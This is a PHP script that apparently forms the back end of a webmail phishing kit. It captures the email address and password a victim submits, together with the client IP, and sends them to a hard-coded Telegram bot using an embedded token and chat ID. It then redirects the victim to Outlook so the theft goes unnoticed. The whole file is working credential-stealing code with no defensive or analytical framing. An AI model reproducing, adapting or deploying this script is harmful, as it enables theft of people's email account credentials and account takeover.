<?php 
$botToken = "7840782498:AAFfkJiWMnGnjKcbvHs1mPsi3iZIQ3Wmz0s"; 
$chatID = "7542479659"; 
 
 
// Create a function to send messages to Telegram 
function sendMessageToTelegram($chatID, $botToken, $message) { 
    $telegramApi = "https://api.telegram.org/bot$botToken/sendMessage"; 
    $data = [ 
        'chat_id' => $chatID, 
        'text' => $message, 
    ]; 
 
    $options = [ 
        'http' => [ 
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n", 
            'method'  => 'POST', 
            'content' => http_build_query($data), 
        ] 
    ]; 
 
    $context = stream_context_create($options); 
    $result = file_get_contents($telegramApi, false, $context); 
 
    return $result; 
} 
 
 
 
$ip = getenv("REMOTE_ADDR"); 
$hostname = gethostbyaddr($ip); 
$message .= "|----------| RESULT webmail By JoCk |--------------|\n"; 
$message .= "|email    : ".$_POST['email']."\n"; 
$message .= "|password : ".$_POST['password']."\n"; 
$message .= "|----------| I N F O S |--------------|\n"; 
$message .= "|Client IP: ".$ip."\n"; 
$message .= "|----------| YOUR WELCOME By JoCk|--------------|\n"; 
$send = ""; 
$subject = "Log webmail By JoCk- From:  [ $ip ]"; 
//$file = fopen("./cool.txt","a");   ///  Directory Of Rezult OK. 
//fwrite($file,$message);  
//{ 
//mail($send, $subject, $message); 
//} 
$praga=rand(); 
$praga=md5($praga); 
 
 
 
    sendMessageToTelegram($chatID, $botToken, $message); 
 
  header("Location: https://outlook.live.com"); 
 
 
 ?> 
 
 